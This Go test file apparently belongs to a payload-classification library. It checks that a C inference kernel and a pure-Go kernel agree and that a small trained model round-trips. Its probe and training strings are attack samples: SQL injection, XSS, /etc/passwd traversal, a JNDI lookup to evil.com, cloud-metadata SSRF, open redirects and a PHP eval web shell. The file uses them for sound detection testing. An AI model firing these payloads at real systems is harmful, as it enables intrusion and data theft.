package secvec_tests

import (
	"math"
	"testing"

	"github.com/yaklang/secvec"
)

// TestCFastPureGoParity verifies that the single-CGO-call C99 -O3 fused inference kernel
// (including DeepV3 + Branchless Oblivious GBDT + Neyman-Pearson Class Biases + Matryoshka Downgrade)
// produces numerically identical predictions (< 1e-4 confidence delta, 100% label match)
// to the pure-Go reference implementation across diverse payloads and both v2 & v3 models.
func TestCFastPureGoParity(t *testing.T) {
	pm, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	if pm.InferenceKernels().Compiled && !pm.InferenceKernels().Prepared {
		t.Fatalf("expected cFast slab to be built on DefaultPayloadModel when CGO is enabled")
	}

	probes := []string{
		"10086",
		"550e8400-e29b-41d4-a716-446655440000",
		"1' UNION ALL SELECT username,password FROM users-- ",
		"<svg/onload=alert(document.cookie)>",
		"../../../../etc/passwd",
		"${jndi:ldap://evil.com/a}",
		"http://169.254.169.254/latest/meta-data/",
		"redirect=https://evil.example.com/login?next=/dashboard",
		"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
		"sqlmap/1.8.4#stable (https://sqlmap.org)",
		"User-agent: *\nDisallow: /admin/\nSitemap: https://example.com/sitemap.xml",
		"[Unit]\nDescription=Edge Service\n[Service]\nExecStart=/usr/bin/edge\n",
		"<?php eval($_POST['cmd']); ?>",
		"!function(e,t){\"use strict\";function n(r){return r&&r.nodeType===1?r.innerHTML:\"\"}}(window,document);",
	}

	verifyParity := func(tag string, m *secvec.Model, dim int) {
		t.Helper()
		for _, s := range probes {
			var vec []float32
			if dim == secvec.DimPVec {
				v1 := secvec.EmbedPayloadString(s)
				vec = v1[:]
			} else {
				v2 := secvec.EmbedPayload2xString(s)
				vec = v2[:]
			}
			pC := m.PredictFastSlice(vec)
			pGo := m.PredictPortable(vec, false)

			if pC.Label != pGo.Label || pC.IsAttack != pGo.IsAttack || pC.IsOOD != pGo.IsOOD {
				t.Errorf("[%s] C99 vs pure-Go verdict mismatch on %q: C=%s(atk=%v,ood=%v,conf=%.6f) vs Go=%s(atk=%v,ood=%v,conf=%.6f)",
					tag, s, pC.Label, pC.IsAttack, pC.IsOOD, pC.Confidence, pGo.Label, pGo.IsAttack, pGo.IsOOD, pGo.Confidence)
			}
			if diff := math.Abs(float64(pC.Confidence - pGo.Confidence)); diff >= 1e-4 {
				t.Errorf("[%s] C99 vs pure-Go confidence drift %.7f (>= 1e-4) on %q: C=%.6f Go=%.6f",
					tag, diff, s, pC.Confidence, pGo.Confidence)
			}
			if diff := math.Abs(float64(pC.AttackProb - pGo.AttackProb)); diff >= 1e-4 {
				t.Errorf("[%s] C99 vs pure-Go attackProb drift %.7f (>= 1e-4) on %q: C=%.6f Go=%.6f",
					tag, diff, s, pC.AttackProb, pGo.AttackProb)
			}
			if diff := math.Abs(float64(pC.ProtoSimilarity - pGo.ProtoSimilarity)); diff >= 1e-4 {
				t.Errorf("[%s] C99 vs pure-Go protoSim drift %.7f (>= 1e-4) on %q: C=%.6f Go=%.6f",
					tag, diff, s, pC.ProtoSimilarity, pGo.ProtoSimilarity)
			}
		}
	}

	verifyParity("DefaultPayloadModel-128d", pm, secvec.DimPVec2x)
	pm64, err := pm.Downgrade(secvec.DimPVec)
	if err != nil {
		t.Fatalf("Downgrade(64): %v", err)
	}
	verifyParity("DefaultPayloadModel-Downgrade64d", pm64, secvec.DimPVec)

	// Train a compact Hybrid DeepV3 + ObliviousForestV3 + Neyman-Pearson Bias model,
	// verify MarshalBinary/DecodeModel round-trip, Downgrade(64) tree pruning, Upgrade(256), and < 1e-4 parity.
	var trainSet []secvec.Sample
	seedClasses := []struct {
		cls      string
		hardNeg  bool
		examples []string
	}{
		{secvec.ClassSQLi, false, []string{"1' OR '1'='1'-- ", "admin' UNION SELECT 1,2,3-- ", "1; SELECT pg_sleep(5)--", "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--"}},
		{secvec.ClassXSS, false, []string{"<script>alert(1)</script>", "<svg/onload=confirm(1)>", "javascript:alert(document.domain)", "<img src=x onerror=alert(1)>"}},
		{secvec.ClassOpenRedirect, false, []string{"redirect=https://evil.com/phish", "next=//attacker.org/login", "returnUrl=https://bad.io/cb", "url=https://evil.example/a"}},
		{secvec.ClassSSRF, false, []string{"url=http://169.254.169.254/latest/meta-data/", "dest=http://127.0.0.1:8080/admin", "target=gopher://127.0.0.1:6379/_INFO", "u=http://localhost:9200/_cat"}},
		{secvec.ClassBenignCodeJS, true, []string{
			"function renderSelect(e){return e.querySelector('select.option')||null;}",
			"!function(t,n){\"use strict\";var r=document.createElement(\"div\");t.exports=r}(module,exports);",
			"export const fetchConfig = async (url) => { const res = await fetch(url); return res.json(); };",
			"package main\nimport \"fmt\"\nfunc main() { fmt.Println(\"SELECT mode enabled\") }\n",
		}},
		{secvec.ClassBenignNaturalText, false, []string{
			"Quarterly security review summary for regional warehouse operations and logistics.",
			"Please submit your reimbursement receipts before Friday afternoon.",
			"The architecture workshop covers distributed consensus and database indexing.",
			"Customer feedback highlights faster checkout latency after the CDN upgrade.",
		}},
	}
	for rep := 0; rep < 6; rep++ {
		for _, sc := range seedClasses {
			for _, ex := range sc.examples {
				trainSet = append(trainSet, secvec.NewPayloadSample2x(sc.cls, ex, sc.hardNeg))
			}
		}
	}

	cfg := secvec.DefaultTrainConfig(secvec.SpacePayload)
	cfg.InputDim = secvec.DimPVec2x
	cfg.Epochs = 12
	cfg.BatchSize = 32
	cfg.TreeCount = 16
	cfg.TreeDepth = 4
	hybrid, err := secvec.Train(trainSet, cfg)
	if err != nil {
		t.Fatalf("Train hybrid V3+GBDT: %v", err)
	}
	if hybrid.ObliviousTreeCount() <= 0 {
		t.Fatalf("expected ObliviousTreeCount() > 0 on trained hybrid model, got %d", hybrid.ObliviousTreeCount())
	}
	hybridCal, err := hybrid.CalibrateNeymanPearsonBiases(trainSet[:48])
	if err != nil {
		t.Fatalf("CalibrateNeymanPearsonBiases: %v", err)
	}
	rawBytes, err := hybridCal.MarshalBinary()
	if err != nil {
		t.Fatalf("MarshalBinary hybridCal: %v", err)
	}
	reloaded, err := secvec.DecodeModel(rawBytes)
	if err != nil {
		t.Fatalf("DecodeModel hybridCal: %v", err)
	}
	if reloaded.ObliviousTreeCount() != hybridCal.ObliviousTreeCount() {
		t.Fatalf("reloaded tree count %d != %d", reloaded.ObliviousTreeCount(), hybridCal.ObliviousTreeCount())
	}
	verifyParity("HybridV3+GBDT+NP-128d", reloaded, secvec.DimPVec2x)

	down64, err := reloaded.Downgrade(secvec.DimPVec)
	if err != nil {
		t.Fatalf("reloaded.Downgrade(64): %v", err)
	}
	if down64.ObliviousTreeCount() <= 0 || down64.ObliviousTreeCount() > reloaded.ObliviousTreeCount() {
		t.Fatalf("expected Matryoshka prefix trees retained in Downgrade(64), got %d (from %d)",
			down64.ObliviousTreeCount(), reloaded.ObliviousTreeCount())
	}
	verifyParity("HybridV3+GBDT+NP-Downgrade64d", down64, secvec.DimPVec)

	up256, err := reloaded.Upgrade(secvec.DimPVec4x)
	if err != nil {
		t.Fatalf("reloaded.Upgrade(256): %v", err)
	}
	if up256.ObliviousTreeCount() != reloaded.ObliviousTreeCount() {
		t.Fatalf("Upgrade(256) lost oblivious trees: got %d want %d", up256.ObliviousTreeCount(), reloaded.ObliviousTreeCount())
	}
}

// Dense signed queries exercise SQ8 screening and FP32 refinement.
func TestDensePrototypeBounds(t *testing.T) {
	m, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	if !m.InferenceKernels().Prepared {
		t.Skip("requires C inference")
	}
	rng := fixtureSplitMix{state: 91}
	for i := 0; i < 128; i++ {
		var v secvec.PVec2x
		for d := range v {
			v[d] = float32(rng.float64()*2 - 1)
		}
		fast := m.PredictFastSlice(v[:])
		ref := m.PredictPortable(v[:], false)
		if fast.Label != ref.Label || math.Abs(float64(fast.Confidence-ref.Confidence)) >= 1e-4 || math.Abs(float64(fast.ProtoSimilarity-ref.ProtoSimilarity)) >= 1e-4 {
			t.Fatalf("dense query %d differs from reference", i)
		}
	}
}
